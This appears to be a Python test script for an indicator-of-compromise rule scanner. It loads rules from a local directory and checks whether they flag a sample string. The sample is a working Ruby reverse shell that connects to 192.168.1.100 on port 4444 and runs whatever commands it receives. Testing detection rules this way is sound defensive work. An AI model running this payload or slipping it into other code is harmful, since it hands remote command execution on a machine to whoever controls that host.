import sys, os, logging
logging.basicConfig(level=logging.WARNING)
sys.path.append(os.path.join(os.getcwd(), 'rules', 'IOC'))
from ioc_manager import IOCManager

manager = IOCManager(os.path.join(os.getcwd(), 'rules', 'IOC'))
if manager.rules:
    payload = 'require "socket"\nserver = TCPSocket.new("192.168.1.100",4444)\nwhile(cmd = server.gets)\n  IO.popen(cmd,"r"){|io|server.print io.read}\nend'
    hits = manager.scan_content(payload, 'ruby_test')
    for h in hits:
        print('HIT:', h['rule_name'])
    if not hits:
        print('NO HITS')
else:
    print('COMPILE FAILED')
